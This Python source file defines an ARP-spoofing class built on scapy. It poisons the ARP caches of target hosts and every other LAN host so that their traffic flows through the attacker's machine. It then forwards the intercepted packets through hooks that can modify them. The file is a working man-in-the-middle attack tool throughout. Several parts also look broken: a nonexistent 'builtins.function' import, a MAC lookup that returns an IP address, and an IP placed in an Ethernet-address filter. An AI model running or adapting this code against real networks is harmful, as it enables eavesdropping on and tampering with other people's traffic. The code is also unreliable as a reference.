from builtins import function

from scapy import all as scapy
from scapy.interfaces import NetworkInterface
from scapy.packet import Packet
from scapy.route import Route

from ARPCachingNetworkEntity import ARPCachingNetworkEntity
from common.filters import ARP_REQUEST_BPF
from common.types import IPAddress, ARPCache, MACAddress


class Spoofer(ARPCachingNetworkEntity):
    _targets: ARPCache

    def __init__(self, interface: NetworkInterface = None, route: Route = None):
        super(Spoofer, self).__init__(interface=interface, route=route)

        self._targets = {}

    @property
    def arp_request_bpf(self) -> str:
        target_mac_bpf = " or ".join((f"ether host {self._query_arp_cache(ip)}" for ip in self._targets))
        return f"arp and {ARP_REQUEST_BPF} and ({target_mac_bpf}) and not ether src {self.ip}"

    def add_target(self, target_ip: IPAddress):
        self._targets[target_ip] = self._query_arp_cache(target_ip)

    def __build_spoofing_packet(self, spoofed_ip: IPAddress, target_ip: IPAddress) -> scapy.packet.Packet:
        target_mac = self._query_arp_cache(target_ip)
        return scapy.Ether(
            dst=target_mac,
            src=self.mac
        ) / scapy.ARP(
            op="is-at",
            psrc=spoofed_ip,
            pdst=target_ip,
            hwsrc=self.mac,
            hwdst=target_mac
        )

    def __spoof_connection(self, first_target: IPAddress, second_target: IPAddress, count=3):
        """
        Make all packets between two hosts go to our MAC address.
        :param first_target: First host to target.
        :param second_target: Second host to target.
        :param count: Number of spoofing packets to send for each direction.
        """
        scapy.sendp(self.__build_spoofing_packet(spoofed_ip=first_target,
                                                 target_ip=second_target),
                    iface=self.interface,
                    count=count)
        scapy.sendp(self.__build_spoofing_packet(spoofed_ip=second_target,
                                                 target_ip=first_target),
                    iface=self.interface,
                    count=count)

    def __spoof_all(self):
        """Spoof all connections of every spoofing target."""
        for target in self._targets:
            for lan_entity in self.lan_entities:
                if target != lan_entity and self.ip != lan_entity:
                    self.__spoof_connection(target, lan_entity)

    def __get_destination_mac(self, received_packet: Packet) -> MACAddress:
        """Get the intended MAC destination of a packet to forward."""
        next_hop = self.get_next_hop(received_packet.getlayer('IP').dst)
        if next_hop == self.gateway:
            dst_mac = self._query_arp_cache(self.gateway)
        elif next_hop == "0.0.0.0":
            dst_mac = self._query_arp_cache(received_packet.getlayer('IP').dst)
        else:
            dst_mac = self._query_arp_cache(next_hop)

        return next_hop

    def __handle_misdirected_packet(self, received_packet: Packet):
        """Forward a packet destined to its true destination."""
        forwarded_packet = received_packet.copy()
        forwarded_packet.getlayer('Ether').src = self.mac
        forwarded_packet.getlayer('Ether').dst = self.__get_destination_mac(received_packet)

        # Apply changes if needed.
        for mangler in self._mangle_filters:
            forwarded_packet = mangler(forwarded_packet) or forwarded_packet

        scapy.sendp(forwarded_packet, iface=self.interface)

    @property
    def _mangle_filters(self) -> list[function]:
        """A list of functions that gets Packet and return Packet."""
        return []
